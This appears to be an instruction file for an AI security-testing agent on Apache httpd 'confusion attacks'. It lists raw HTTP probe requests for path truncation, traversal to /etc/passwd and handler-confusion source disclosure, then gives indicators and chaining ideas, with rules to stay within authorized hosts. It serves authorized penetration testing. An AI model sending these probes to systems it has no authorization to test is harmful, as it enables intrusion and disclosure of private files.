---
name: apache-confusion-attacks
description: Exploit Apache httpd semantic parsing ambiguities for ACL bypass, SSRF, source disclosure, and RCE. Use when Apache httpd detected (Server header, .htaccess, mod_rewrite).
---

# Apache Confusion Attacks

## Execution boundary

Use the agent's provided execution interfaces to implement this method in standard-library code, or use exposed browser, HTTP/DNS, socket, and file operations. Do not discover, install, or invoke host utilities or external security tools, including via subprocesses; do not call provider SDKs or capability-specific helper APIs. Target API requests and source/payload snippets describe the application being assessed. A missing named tool is not a blocker: implement its relevant logic directly. Only if an essential operation cannot be implemented with the available interfaces, identify that operation and explain what remains unverified.

## Pattern
- Apache httpd with mod_rewrite enabled (common in most deployments)
- Multiple modules processing same request (mod_rewrite, mod_alias, mod_cgi)
- Handler field inconsistencies across module pipeline
- DocumentRoot-relative path resolution in use

## Probe
**Filename Confusion — path truncation via `%3F`:**
```http
GET /admin.php%3Fooo.php HTTP/1.1
Host: target.example

GET /user/orange%2Fsecret.yml%3F HTTP/1.1
Host: target.example

```
**DocumentRoot Confusion — source disclosure:**
```http
GET /var/www/html/../../etc/passwd HTTP/1.1
Host: target.example

GET /server-status%3Ffoo HTTP/1.1
Host: target.example

```
**Handler Confusion — force source disclosure:**
```http
GET /cgi-bin/../app.php HTTP/1.1
Host: target.example

GET /index.php/etc/passwd HTTP/1.1
Host: target.example

```
Each request above is a separate probe. Preserve request-target bytes and compare with its unmodified path. These are configuration-dependent candidates: determine whether `%3F` changes query/filename interpretation and whether `%2F` is decoded differently by rewrite and filesystem modules. A handler-confusion claim requires evidence that the handler actually changed.

Prefer a known, harmless test file with a unique marker to a sensitive system file. Stay within authorized virtual hosts and paths. If a reproduction needs a configuration change, use an isolated fixture and restore it afterward.

## Indicators
- 200 response with file content from outside expected paths
- PHP/CGI source code returned as plaintext (handler confusion)
- ACL-protected paths accessible with modified URL
- Error pages revealing internal path structure

Status or error differences are leads. Confirm file disclosure with exact expected content, ACL bypass with a denied-versus-authorized control, and handler confusion with source returned where execution was expected. Preserve the relevant rewrite rules and module/version context when available; paths alone do not establish these conditions.

## Chain With
- web-cache-deception-path (Apache confusion + CDN cache = stored WCD)
- unicode-normalization-bypass (combine encoding tricks with path confusion)

## Reference
https://blog.orange.tw/posts/2024-08-confusion-attacks-en/
